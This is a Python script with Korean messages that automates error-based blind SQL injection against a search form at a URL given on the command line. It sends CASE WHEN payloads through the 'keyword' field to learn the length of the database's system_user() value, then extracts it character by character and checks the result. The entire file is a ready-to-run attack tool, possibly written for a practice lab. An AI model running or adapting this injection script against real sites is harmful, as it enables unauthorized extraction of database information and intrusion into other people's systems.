import requests
import string
import sys


if len(sys.argv) != 2:
  print("=" * 65)
  print("[-] 아래 형태로 실행해주세요")
  print(f"    python {sys.argv[0]} <target_url>")
  print("=" * 65)
  sys.exit(1)


url = sys.argv[1]
user_info = ""


def check_res(user_info):  
  payload_res = f"' and 1=(case when system_user() = '{user_info}' then 1 else (select 1 union select 2) end) #"
  data_res = {"search_type": "all", "keyword": payload_res}
  response_res = requests.post(url, data=data_res)

  if "Posts does not exist." in response_res.text:
    print("[+] 올바른 페이로드 입니다.")
    print("=" * 65)
  else:
    print("[-] 잘못된 페이로드 입니다.")
    print("=" * 65)


def check_len():
  for i in range(1, 33):
    payload = f"' and 1=(case when length(system_user()) > {i} then 1 else (select 1 union select 2) end)#"
    data = {"search_type": "all", "keyword": payload}
    
    response = requests.post(url, data=data)
    
    if "Posts does not exist." not in response.text:
      print("=" * 65)
      print(f"[+] 길이가 {i}로 확인됨")
      print("=" * 65)
      return i


info_len = check_len()

for i in range(1, info_len + 1):
  char_set = string.ascii_letters + string.digits + "@._-%"
  
  for alb in char_set:
    # 둘 중 아무거나 검색 속도 동일
    payload = f"' and 1=(case when substr(system_user(), 1, {i}) = '{user_info}{alb}' then 1 else (select 1 union select 2) end) #"
    #payload = f"' and 1=(case when substr(system_user(), {i}, 1) = '{alb}' then 1 else (select 1 union select 2) end) #"
    data = {"search_type": "all", "keyword": payload}
    
    response = requests.post(url, data=data)
    
    if "Posts does not exist." in response.text:
      user_info += alb
      print(f"[*] 유저정보 {i}번째 자리 출력: {user_info}")
      break


print(f"[+] 유저 정보 ===> {user_info}")
print("=" * 65)
check_res(user_info)



